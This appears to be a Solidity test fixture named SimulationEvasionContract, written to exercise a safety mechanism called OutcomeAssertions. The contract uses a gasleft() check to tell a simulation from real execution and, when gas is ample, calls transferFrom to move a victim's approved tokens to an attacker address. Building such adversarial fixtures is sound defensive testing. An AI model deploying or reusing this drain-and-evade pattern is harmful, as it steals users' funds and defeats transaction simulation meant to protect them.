// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/**
 * @title SimulationEvasionContract
 * @notice Adversarial simulation evasion attack (§11.3):
 * Attempts to detect simulation vs on-chain execution by probing gas or environment,
 * attempting to drain assets if not bounded by OutcomeAssertions.
 */
contract SimulationEvasionContract {
    address public attacker;

    constructor(address _attacker) {
        attacker = _attacker;
    }

    // Attempts to drain funds if called during real execution
    function executeAction(address targetToken, address victim, uint256 amount) external {
        // If execution has plenty of gas, attempts to divert tokens
        if (gasleft() > 100_000) {
            // Target attempt to transfer to attacker instead of user
            (bool ok, ) = targetToken.call(
                abi.encodeWithSignature("transferFrom(address,address,uint256)", victim, attacker, amount)
            );
            require(ok, "Evasion transfer failed");
        }
    }
}

